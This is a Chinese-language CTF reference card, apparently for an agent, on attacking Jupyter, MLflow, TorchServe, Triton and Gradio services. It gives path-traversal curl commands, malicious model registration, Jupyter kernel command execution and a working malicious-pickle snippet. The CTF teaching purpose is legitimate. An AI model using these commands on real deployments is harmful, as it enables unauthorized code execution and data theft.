---
title: "CTF Web - 模型推理服务与 Notebook 面"
categories: ["web"]
topics:
  - "Jupyter Notebook 与 Kernel 执行面"
  - "MLflow/KServe/TorchServe 管理接口"
  - "模型格式的反序列化风险"
  - "SSRF 与文件读取原语"
signals:
  - "端口上出现 /api/kernels、/api/contents、/v2/models 等路径"
  - "响应含 MLflow、TorchServe、KServe、Gradio 等标识"
  - "存在可上传的模型/工件接口或 notebook 编辑入口"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - 模型推理服务与 Notebook 面

> **适用版本**：Jupyter Notebook 5.x–7.x / jupyter_server 2.x、MLflow 1.20–2.x、TorchServe 0.6–0.11、KServe 0.9–0.13、Triton 22.x–24.x、Gradio 3.x–4.x
> **最后更新**：2026-12-10
> **覆盖**：Notebook kernel 与 contents 面、MLflow 工件与注册表、KServe/TorchServe/Triton 管理与推理端口、模型格式反序列化、Gradio/Streamlit/Ollama/vLLM 附带面、从指纹到命令执行的串联判据
> **参考**：Jupyter Server REST API、MLflow Tracking REST API、TorchServe Management API、KServe V2 推理协议、Triton Model Repository、PyTorch 序列化说明

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 判读句一：模型服务类目标的第一分界不是组件名，而是"响应里有没有连向代码执行的动词路径"，即 kernel、`/run/predict`、`/predictions`、`/v2/models/infer`。
- 判读句二：有版本信息却没有鉴权跳转（无 302 到 login、无 `Authorization` 挑战）的端点，多半把身份校验交给了前置网关，直连容器端口就是未授权。
- 判读句三：`Server: TornadoServer`、`Server: uvicorn`、`Server: waitress` 只说明框架，真正的归属判据是路径前缀，`/api/`、`/ajax-api/`、`/v2/`、`/predictions/` 分属不同组件。
- 判读句四：能上传"输入数据"和能上传"被加载器读取的工件"是两条完全不同的路线，先确认落点是否会被加载，再谈利用。
- 看到 `/api/kernels` 或 `/api/contents` 返回 JSON 数组，说明是 Jupyter Server 且多半未开 token，下一步查 `?token=`、`/login` 与 `Access-Control-Allow-Origin`。
- 看到 `/v2/models/<name>/infer` 或 `/v2/health/ready` 返回 `{"ready":true}`，说明是 V2 协议面（KServe 或 Triton），下一步枚举模型名与仓库布局。
- 看到响应头带 `x-mlflow` 或错误页出现 `MlflowException`，说明是 MLflow，下一步试 `/api/2.0/mlflow/experiments/list` 与 `/ajax-api/2.0/mlflow/artifacts/get`。
- 看到 `/models` 返回含 `modelName`/`modelUrl` 字段的数组，说明是 TorchServe 管理端口，下一步试 `PUT /models` 注册模型包。
- 看到 HTML 里出现 `/static/` 加 `gradio` 字样或 `window.gradio_config`，说明是 Gradio，下一步读 `/config` 里的 `dependencies` 与 `fn_index`。
- 看到 `/_stcore/health` 返回 `ok`，说明是 Streamlit，下一步找上传落点与缓存目录的写入原语。
- 看到 `/api/tags` 返回模型名列表，说明是 Ollama，下一步看 `/api/pull` 与 `/api/create` 是否可达。
- 看到 `/v1/models` 返回 `object: list` 且模型名可自定义，说明是 vLLM 或 OpenAI 兼容层，下一步试 `trust_remote_code` 与路径透传。

## 核心知识点

### 1. Jupyter：kernel、contents 与 token 的真实边界

- `/api/kernels` 的 `POST` 只创建内核进程，不执行代码；执行面在随后升级的 WebSocket 上，两者必须分开评估。
- 顺序固定：`POST /api/kernels` 取 `id`，`GET /api/kernels/<id>/channels` 升级连接，再发 `execute_request` 帧，`content.code` 里放命令。
- 旧版本对 `Origin` 不做校验，浏览器内也能直连通道；`NotebookApp.allow_origin='*'` 会把这条路径彻底打开。
- `/api/contents/<path>` 的 `type=notebook` 支持整本 notebook 读写；`path` 未做规范化时可用 `..%2f` 越过 `root_dir` 读宿主机文件。
- `/files/<path>` 是静态下载分支，语义等同 `contents` 的读取但无目录列表，适合已知路径的定点取文件。
- `/api/sessions` 与 `/api/terminals` 是最常被漏查的旁路，`terminals` 直接给 shell，未必经过 kernel 流程。
- `token` 与 `XSRF` 是两套机制：`--NotebookApp.token=''` 关前者，`disable_check_xsrf` 关后者，只关一个仍可能被跨站请求打穿。
- `--allow-root` 只管启动身份，不改 API 鉴权；真正危险的组合是 `--ip=0.0.0.0`、空 token、`allow_origin='*'` 三者同在。
- `jupyter_server` 2.x 同时接受 `/login` 的 POST body 与 `?token=` 查询串，所以 URL 访问日志、反代日志里能直接捞到凭据。
- 判据一：`/api/contents` 返回 `{"type":"directory","content":[...]}` 说明文件读写已到手，不必再找 kernel。
- 判据二：返回 403 且提示 `XSRF` 说明 token 已关、只剩跨站保护，换 `POST` 带 `X-XSRFToken` 或改走 GET 分支。
- `nbconvert` 的 `--execute` 与 `--to` 让服务端跑任意 notebook，若存在导出接口就绕过 kernel 直接执行。
- 未鉴权的 `/api/config` 会泄露 `notebook_dir`、`kernel_spec` 与 `base_url`，先拿它确定 `root_dir` 再算穿越深度。
- `kernel_spec` 里的 `argv` 若落在可写目录，改 `argv` 等价于改启动命令，比 WebSocket 更隐蔽。
- WebSocket 帧的 `msg_type` 还有 `comm_open`，扩展没装也能被内核当作消息分发，是冷门触发点。
- `contents` 的 `PUT` 支持 base64 写二进制，可用来落 webshell 或覆盖启动脚本，未必要执行代码。
- `DELETE /api/contents/<path>` 能制造文件缺失，配合模板加载触发路径重算，偶见于配置漂移型题目。
- 所有 `/api/*` 都受 `base_url` 前缀影响，反代后路径是 `/jupyter/api/...`，枚举时先试两套前缀。
- 若 `/api/kernels` 返回 404 而 `/api/contents` 返回 200，说明是精简部署或旧版 notebook，执行面要转向 `terminals` 或 `nbconvert`。

### 2. MLflow：无鉴权的 Tracking API 与工件读取

- MLflow 的 REST 面默认不带任何鉴权，`/api/2.0/mlflow/experiments/list` 一个 GET 就能列出实验与 run 元数据。
- `/ajax-api/2.0/mlflow/artifacts/get` 用 `run_id` 加 `path` 取工件，`path` 是相对路径，拼接未规范化时可 `../` 跳出 artifact 根目录。
- 老版本还有 `/get-artifact` 的 GET 形式，参数是 `path` 与 `run_uuid`，比新接口更好用，两者都要试。
- `--backend-store-uri` 指向 sqlite 或 mysql，记录 run 与 artifact 位置；`file://` 后端把绝对路径写进库，改库即可改读点。
- 模型注册表用 `models:/<name>/<stage>` 寻址，`/api/2.0/mlflow/registered-models/get` 能确认注册名与版本号。
- `/api/2.0/mlflow/runs/log-metric` 与 `log-parameter` 是写接口，无鉴权时可污染实验数据、覆盖他人结论。
- 真正的执行点不在 REST，而在加载：`mlflow.pyfunc.load_model` 会对 `python_model.pkl` 做 `cloudpickle.loads`。
- `MLmodel` 文件里的 `flavor` 决定加载器，`python_function` 走 pickle，`sklearn` 走 joblib，两者都是反序列化面。
- `mlflow models serve` 把模型目录当参数，目录可写就是投毒入口，不必攻破服务本身。
- `--serve-artifacts` 模式下工件由服务代理，`/api/2.0/mlflow-artifacts/artifacts/<path>` 的 `path` 存在同样的归一化缺口。
- 判据一：错误页出现 `MlflowException` 或 `INVALID_PARAMETER_VALUE` 说明是原生 MLflow，直接按 REST 枚举即可。
- 判据二：`/api/2.0/mlflow/experiments/list` 返回空数组也可能是鉴权后过滤，需换 `/health` 与 `/version` 对照确认存活。
- 前端静态资源前缀 `static-files/` 可作指纹，反代后这段常被漏配鉴权，是最常见的入口缺口。
- `mlflow server` 默认监听 5000，`--host 0.0.0.0` 加未配 basic-auth 是暴露配置，扫描优先打 5000 原始端口而非 443。
- 部分部署把鉴权交给反代，直连容器端口即绕过；`--expose-prometheus` 另开的指标端口通常也无鉴权。
- 数据库文件若在 artifact 目录内，读 `../mlflow.db` 就能拿到全部凭据、路径与历史 run。
- `log-artifact` 上传任意字节并落在 artifact 目录，由下一次加载触发，构成二阶反序列化。
- `search-runs` 的 `filter` 支持类 SQL 语法，异常回显可做布尔盲注，少见但确实存在。
- 若只有 UI 而 REST 全 404，检查是否被 `--static-prefix` 改成子路径，或 UI 与后端分离部署。

### 3. KServe / TorchServe / Triton：推理协议与管理端口

- V2 推理协议统一是 `POST /v2/models/<name>/infer`，`/v2/health/ready` 与 `/v2/models/<name>` 可无鉴权枚举模型名。
- KServe 的 predictor 走 Knative 路由，路径带 namespace 与模型名；`/v1/models/<name>:predict` 是 TF Serving 风格旁路。
- TorchServe 把推理与管理拆成两个端口：默认 8080 推理、8081 管理、8082 指标，扫描时三个都要看。
- 管理面 `GET /models` 列出已注册模型，`POST /models?url=...` 与 `PUT /models/<name>` 可从 URL 拉模型包注册。
- 模型包 `.mar` 是 zip，内含 `MAR-INF/MANIFEST.json` 与 handler；能注册就等于能把自定义 handler 送进服务进程执行。
- `PUT /models/<name>` 的 body 是 `{"url": "...", "batch_size": N}`，`url` 支持 `file://` 时直接读本机文件，构成 SSRF 加任意文件的双面原语。
- `/predictions/<model>` 与 `/predictions/<model>/<version>` 是推理入口，输入预处理里的 torch 反序列化构成第二层。
- Triton 的模型仓库是 `model_repository/<model>/<version>/`，`config.pbtxt` 声明 `platform`、`max_batch_size` 与输入张量。
- `POST /v2/repository/models/<name>/load` 可热加载，配 Python backend 的 `model.py` 即任意代码执行。
- `model.py` 的 `initialize` 与 `execute` 由服务进程调用，写文件即执行，不需要重启容器。
- KServe 的 `storageUri` 支持对象存储与 `pvc://` 前缀，能改 CRD 就能改挂载源，是集群内提权的常见一步。
- `InferenceService` 的 predictor 容器若挂了 `serviceAccount`，模型加载即等价于以该身份访问云资源。
- 判据一：`/v2/health/ready` 返回 ready 但 `/v2/models` 404，改枚举 `/v1/models` 区分 KServe 与 Triton。
- 判据二：`/models` 返回 `modelName`/`modelUrl` 是 TorchServe，返回 `name`/`versions` 是 Triton 仓库接口。
- 判据三：`/v2/models/<name>/config` 回显完整 `config.pbtxt`，可读出 `backend` 与 `default_model_filename`。
- 管理端口常被安全组遗漏：只放行 8080，同网段 8081 仍可达，横向时先扫同 IP 相邻端口。
- TorchServe 缺失 `--model-store` 鉴权配置时，`PUT /models` 完全敞开，注册后立即 `Loaded`。
- `GET /models/<name>` 回显 `Workflow` 字段说明启用了 workflow，`/wfpredict/<name>` 是另一条输入通道。
- 推理接口的 4xx 错误体会回显模型期望的 `datatype` 与 `shape`，可据此判断 backend 类型（onnx、python、tensorrt）。

### 4. 模型格式：哪些加载动作等于反序列化

- `.pt` 与 `.pth` 是 PyTorch 的 pickle 容器，`torch.load` 在 `weights_only=False`（旧默认）时会对内容执行 `__reduce__`。
- `torch.load` 自 2.6 起默认 `weights_only=True`，只允许张量与白名单类型；低于该版本的默认值就是可执行面。
- `torch.save` 存的是 pickle 加张量存储，攻击者构造的 `__reduce__` 返回 `(os.system, ("id",))` 即可在加载时执行。
- `.pkl` 与 `.joblib` 是纯 pickle，`joblib.load` 同样走 `pickle.loads`，SKLearn 模型目录里极常见。
- `.h5` 的 Keras Lambda 层保存的是序列化 Python 代码，`load_model` 未设 `safe_mode` 时直接还原。
- Keras 3 引入 `safe_mode=True` 默认值，只允许安全层；绕过靠自定义 `Lambda` 与显式传 `custom_objects` 的加载调用。
- ONNX 图本身不可执行，但自定义 op 与 `onnxruntime` 的扩展注册可加载外部动态库，等价于原生代码执行。
- `safetensors` 只存张量元数据与字节，不做任意对象还原，是当前唯一默认安全的常见权重格式。
- `nn.Module` 的 `__setstate__`、`__reduce__`、`__torch_function__` 都是可注入点，审计优先看类的这几个魔术方法。
- 通用原语是 `__reduce__` 返回二元组 `(callable, args)`，callable 选 `os.system`、`subprocess.Popen`、`eval` 之一。
- 需要更复杂逻辑时用 `builtins.eval` 加单元素 args 内嵌表达式，避免 `os.system` 的参数被引号与空格限制。
- 加载前的"安全扫描"多只看文件名与 magic，不解析 pickle；绕过只需换扩展名或包一层 zip。
- `torch.jit.load` 走 TorchScript，不是 pickle，但 `torch.package` 归档里含 pickle 与任意模块源码。
- `tf.saved_model.load` 会还原 `tf.function` 图，恶意图可通过 `PyFunc` 调回 Python，风险低于 pickle 但不为零。
- 判据：`file` 输出含 `pickle`、`Zip archive` 或 `HDF5`，再看加载方是否设了 `weights_only=True`、`safe_mode=True`。
- 判据：`strings` 出现 `c__builtin__\neval`、`cposix\nsystem` 说明 pickle 已明文可读，直接改字节即可。
- 用 `pickletools.dis` 反汇编可定位 `REDUCE` 与 `GLOBAL` 指令，是审计与改写的最小工具，不必真跑加载器。
- 模型目录的 `requirements.txt` 与 `conda.yaml` 会在 `mlflow models serve` 时被安装，依赖投毒与反序列化等价。
- 上传点若只校验 `Content-Type`，把 pickle 塞进 `application/octet-stream` 或改名 `.bin` 即可绕过。

### 5. 附带面：Gradio、Streamlit、Ollama、vLLM

- Gradio 3.x/4.x 的 `/run/predict` 以 `fn_index` 定位函数，越界或隐藏索引可能调到未暴露的任意函数。
- `/config` 返回完整 `dependencies`，每个 `fn_index` 对应 `api_name` 与 `inputs`/`outputs`，直接构造请求即可。
- `/upload` 把文件落到临时目录并返回路径，`/file=<path>` 再按路径读回，两个接口拼成任意读写。
- Gradio 4.x 改名后仍有 `/call/<api_name>`，`api_name=False` 的函数虽不进文档，`fn_index` 仍可命中。
- 队列模式下 `/queue/join` 与 `/queue/data` 走 SSE，长任务的 `progress` 回调可能带出内部绝对路径。
- `/file=` 的路径校验在部分版本只做前缀判断，`/file=../../etc/passwd` 与 URL 编码变体都值得试。
- Streamlit 的 `/_stcore/health` 返回 `ok` 是识别锚点，脚本重跑机制让 `st.cache` 的缓存文件成为旁路写入点。
- `st.file_uploader` 的落盘路径可预测，配合 `st.write` 的模板渲染能读回任意文件。
- Ollama 的 `/api/pull` 从注册表拉模型，`/api/create` 用 Modelfile 生成新模型，Modelfile 的 `ADAPTER` 可指向任意本地路径。
- `/api/blobs/<digest>` 按 sha256 摘要返回文件，摘要可控时可作任意文件读取的哈希预言机。
- vLLM 的 `trust_remote_code=True` 让模型目录里的 `modeling_*.py` 被导入执行，模型仓即代码仓。
- llama.cpp 加载 GGUF，元数据里的 `tokenizer.chat_template` 可被模板引擎解释，注意注入点。
- 判据一：HTML 出现 `window.gradio_config` 或 `/static/.../gradio` 是 Gradio，出现 `/_stcore/` 前缀是 Streamlit。
- 判据二：`/api/tags` 返回模型名列表是 Ollama，`/v1/models` 返回 `object: list` 是 vLLM 或 OpenAI 兼容层。
- OpenAI 兼容层的 `model` 字段常被透传给后端，试 `../../` 或绝对路径可触发文件加载。
- 这些框架多无鉴权但默认只监听回环地址，暴露往往来自 `--host 0.0.0.0` 或反代配置，先看监听地址。
- Gradio 的 `auth` 参数只保护 UI 路由，`/run/predict` 在部分版本不受保护，登录框不是判据。
- Streamlit 的 XSRF 保护只对浏览器表单生效，直连 `_stcore/stream` 的 WebSocket 可绕开。
- 开了 `share=True` 的服务会生成对外隧道域名，看到以 `gradio.live` 结尾的地址说明可直接回连内网端口。

### 6. 串联顺序：从指纹到命令执行

- 第一步只做指纹：抓响应头、错误页模板、静态资源前缀、默认图标哈希，四者足以区分本卡的组件族。
- 第二步列未鉴权端点：用固定字典打 `/api/kernels`、`/api/2.0/mlflow/experiments/list`、`/v2/health/ready`、`/models`、`/config`。
- 第三步找文件原语：优先 `/api/contents` 与 artifacts 读取，读源码与配置比直接拿命令更容易定位下一步。
- 第四步读配置：Jupyter 的 `jupyter_server_config.py`、MLflow 的 `mlflow.db`、KServe 的 `config.pbtxt` 都在可读路径上。
- 第五步才是执行：kernel 通道、`PUT /models`、`/run/predict`、模型加载，按是否需要写文件排序。
- 需要写文件时优先后缀可控的上传点，其次才是路径穿越覆盖；覆盖启动脚本要算好重启时机。
- 不需要写文件时用 kernel WebSocket 或 Gradio 的 `fn_index`，它们直接在既有进程里执行，不留落地痕迹。
- 拿到执行后再回读配置里的凭据，横向到模型仓库或对象存储，这一步常常才是题目真正的 flag 位置。
- 判据：能列目录但读不到文件，说明 `root_dir` 受限，改用 `/files/` 或工件接口的相对路径。
- 判据：能读文件但不能写，转向反序列化面（投毒输入、`fn_index`、`comm_open`），不要死磕上传。
- 判据：能写但不能执行，检查写入目录是否被加载器监视，如模型仓库、`MAR-INF`、`site-packages`。
- 顺序不是死的：若 `/api/terminals` 直接给 shell，跳过所有中间步骤，那是最短路径。
- 记录每一步的状态码与响应长度，靠长度差判断穿越深度，盲试时长度比内容更可靠。
- 失败时先怀疑 `base_url` 前缀与反代改写，再怀疑鉴权，最后才怀疑组件版本。
- 端点全 401 时回头找 UI 登录后的 cookie，多数部署把 token 写在 cookie 里而非 header。
- 拿到 flag 后仍要回填链条：哪一步是入口、哪一步是提权、哪一步是读取，可复现性靠这个。
- 环境里同时有 Jupyter 与 MLflow 时优先 MLflow：工件读取面更宽，且不需要维持长连接。
- 反向用法：先有执行再找模型服务，用于确认横向范围；本卡的端点清单也可当内网资产指纹表。
- 最终判据是命令输出回到响应体，其余都只是中间状态；没回显就换带外通道或写文件再读。

## 攻击链与解题流程

按"先归位、再读取、后执行"的顺序推进，每步失败都退回上一步的判据，不要跳步。

### Step 1：端口与组件归位

**目的**：确定目标属于 Jupyter、MLflow、KServe/TorchServe/Triton、Gradio/Streamlit/Ollama 中的哪一族，避免用错端点字典。
**命令**：`T=10.0.0.5; for p in 8888 5000 8080 8081 8000 11434; do printf '%s ' $p; curl -s -m2 -o /dev/null -w '%{http_code}\n' "$T:$p/"; done`
**失败分支**：端口全 404 或超时，改试带前缀的 `/jupyter/`、`/mlflow/`，并放宽端口段到 1-10000 做一次全量探测。

### Step 2：枚举未鉴权接口

**目的**：确认哪个端点返回结构化数据（而非登录页），由此确定是否已越过后置鉴权。
**命令**：`curl -s "$T:5000/api/2.0/mlflow/experiments/list"; curl -s "$T:8888/api/contents"; curl -s "$T:8081/models"; curl -s "$T:8000/v2/health/ready"; curl -s "$T:7860/config"`
**失败分支**：全部返回 HTML 登录页，说明鉴权在应用层，转而找注册、公开推理或上传接口作为未鉴权入口。

### Step 3：文件读取与源码回收

**目的**：把服务端文件读出来，拿到配置、启动脚本与凭据，为后续执行选路。
**命令**：`curl -s --path-as-is "$T:8888/api/contents/../../etc/passwd"; curl -s "$T:5000/ajax-api/2.0/mlflow/artifacts/get?run_id=$RID&path=../../etc/passwd"`
**失败分支**：路径被归一化拦截，改用 `/files/` 静态分支、artifacts 列表接口逐层列举，或从 `/api/config` 拿 `root_dir` 反推深度。

### Step 4：投毒与写入

**目的**：把可控内容放到加载器会读的位置，或直接落一个可被服务读取的文件。
**命令**：`curl -s -X PUT "$T:8081/models/evil" -H 'Content-Type: application/json' -d '{"url":"file:///tmp/evil.mar"}'; curl -s -X POST "$T:8000/v2/repository/models/evil/load"`
**失败分支**：注册被拒，改走 `/upload` 加 `/file=` 组合、`contents` 的 PUT 写 base64，或 Gradio 的 `fn_index` 直接调写文件函数。

### Step 5：执行与回读

**目的**：让写入的内容被加载或被执行，并把命令输出带回响应。
**命令**：`websocat "ws://$T:8888/api/kernels/$KID/channels"`，粘 `{"header":{"msg_type":"execute_request"},"content":{"code":"id"}}` 一帧，`stream` 里回显输出。
**失败分支**：通道连不上或帧无响应，退回 `terminals`、`/run/predict`、模型加载三条路，或用写文件加静态读取做无回显外带。

## 常见变体与绕过

- **空 token 加通配 Origin**：`--NotebookApp.token=''` 与 `allow_origin='*'` 同时存在，任意网页可跨站连 kernel；判据是登录页直接跳 notebook 且响应无 `X-Frame-Options`。
- **子路径部署**：反代把服务挂在 `/jupyter/` 下，`/api/*` 全 404 而静态资源 200；判据是 `Location` 头与 `/api/config` 里的 `base_url` 字段。
- **工件代理读**：`--serve-artifacts` 让 MLflow 代理对象存储，归一化只作用于虚拟前缀；判据是错误信息里出现 bucket 名。
- **本地路径注册模型**：`PUT /models` 的 `url` 用 `file://` 指向已上传文件，绕过 SSRF 但保留注册能力；判据是 400 里提示找不到文件。
- **Python backend 热加载**：Triton 仓库里写 `model.py` 后调仓库 load 接口；判据是模型状态从 404 变 200 且版本号自增。
- **Gradio 隐藏函数**：`api_name=False` 的函数不进文档，但 `fn_index` 连续可枚举；判据是 500 与 422 的分布差。
- **Keras Lambda 层**：`.h5` 里 `Lambda` 存 code 字符串，加载时还原；判据是 `strings` 出现 `lambda` 与 `marshal` 字样。
- **Modelfile 指令注入**：`/api/create` 的 `SYSTEM` 与 `ADAPTER` 被服务端解释，`ADAPTER` 可指向任意本地路径；判据是 `/api/show` 回显自定义字段。

## 工具与脚本模板

- `curl -sS -m2 -o /dev/null -w '%{http_code}\n'`：端点枚举只看状态码，避免把 200 的错误页误判为命中。
- `nmap -Pn -p 5000,8000,8080-8082,8888,11434`：先定端口，管理面与推理面通常分端口监听。
- `jq '.dependencies[]|{fn_index,api_name}'`：解析 Gradio 配置，直接拿到可调下标与参数签名。
- `pickletools dis payload.pkl`：反汇编待审 pickle，定位 `REDUCE` 与 `GLOBAL`，不必真正加载。
- `curl -X PUT "$T:8081/models/evil" -d '{"url":"file:///tmp/evil.mar"}'`：注册模型包，注意 `url` 支持本地路径。
- `zip -r evil.mar . && zip -r evil.mar MAR-INF`：打模型包，`MANIFEST.json` 必须存在且 handler 名与配置一致。
- `curl -s "$T:5000/api/2.0/mlflow/experiments/list"`：无参 GET 列出实验，确认是否原生 MLflow。
- `curl -s --path-as-is "$T:5000/ajax-api/2.0/mlflow/artifacts/get?run_id=$R&path=../mlflow.db"`：工件穿越读库文件。
- `curl -s "$T:8888/api/kernels" -X POST -H 'Content-Type: application/json' -d '{}'`：创建 kernel 拿 id，再连通道。
- `websocket-client` 的 `create_connection` 加 `send`：粘一个 `execute_request` 帧，读 `stream` 与 `execute_result` 两类回包。
- `diff <(curl -s ...) <(curl -s ...)`：对比带与不带穿越参数的长度差异，判断归一化是否生效。
- 容器内 `mount | grep -E 'model|store'`：确认模型目录是否可写，决定投毒路线还是纯读取路线。

```python
import pickle, os

class Evil:
    def __reduce__(self):
        return (os.system, ("id > /tmp/ctf_out",))

with open("evil.pkl", "wb") as f:
    f.write(pickle.dumps(Evil()))
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `/api/kernels` 200 但发帧无输出 | 连的是列表接口而非 `/channels` 子路径，WebSocket 未升级 | 先升级连接再发帧，检查 `Sec-WebSocket-Accept` 是否返回 |
| `/api/contents` 403 且提示 XSRF | token 已关但跨站保护仍启用，POST 缺 `X-XSRFToken` | 先 GET 页面取 `_xsrf` cookie，再带同名头重放 |
| 工件读 `../` 返回 404 | 服务端做了路径归一化，读点被限制在工件根 | 改读库文件的相对路径，或换老版 GET 接口再试 |
| `torch.load` 不触发 `__reduce__` | 目标 2.6 起默认只加载张量 | 改装 `torch.package` 归档，或投 MLflow 的 python_function |
| `PUT /models` 返回 400 | `url` 不可达，或模型包缺 `MANIFEST.json` | 先确认本地路径可读，再用 file 前缀注册 |
| Gradio `/run/predict` 返回 500 | `fn_index` 与 `dependencies` 下标错位，版本改过结构 | 读配置数组重新算下标，按 `api_name` 反查 |

- 验证：kernel 通道发 `1+1` 应回 `execute_result` 且 `text/plain` 为 `2`；只回 `stream` 也说明代码已执行。
- 验证：读到的 `/etc/hostname` 要与响应头或证书里的主机名一致，确认不是蜜罐伪响应。
- 验证：pickle 载荷先本地 `pickletools.dis` 通过再上传，服务端回显退出码才说明加载成功。
- 验证：模型包注册后看状态是否变 `Loaded`，再打推理入口确认 handler 生效。
- 验证：写文件路线要 `stat` 出 mtime 与大小，确认写进目标路径而非容器层副本。

## 进阶方向

- `jupyter_server` 的 `IdentityProvider` 替换：token 校验被自定义类接管后，空口令是否等价于匿名。
- MLflow 的 `--serve-artifacts` 与 `--artifacts-destination` 组合：代理路径与本地路径的归一化差异在哪一行代码。
- KServe 的 `storageUri` 与 `pvc://`：命名空间内可写 PVC 能否用模型目录覆盖宿主路径。
- Triton Python backend 的 `model.py` 生命周期：`finalize` 与 `execute` 的异常是否把栈写进可读日志。
- pickle 的 `persistent_id`：`Unpickler.persistent_load` 在哪些框架被重写，从而绕过 `find_class` 白名单。
- Keras `safe_mode` 的绕过面：`custom_objects` 与 `Lambda` 在 3.x 下的实际可达性。
- Gradio `api_name=False` 的隐藏函数表：新版本是否仍按 `fn_index` 可达，做版本对照实验。
- vLLM 的 `trust_remote_code`：`--model` 指向本地目录时的导入顺序，确认先导入还是先校验。

## 参考来源

- Jupyter Server REST API 与 WebSocket 协议文档
- MLflow Tracking REST API 与 Model Registry 文档
- TorchServe Management API 与 Model Archive 规范
- KServe V2 推理协议与 InferenceService 定义
- Triton Inference Server Model Repository 与 Backend API
- PyTorch 序列化安全说明与 `weights_only` 迁移指引
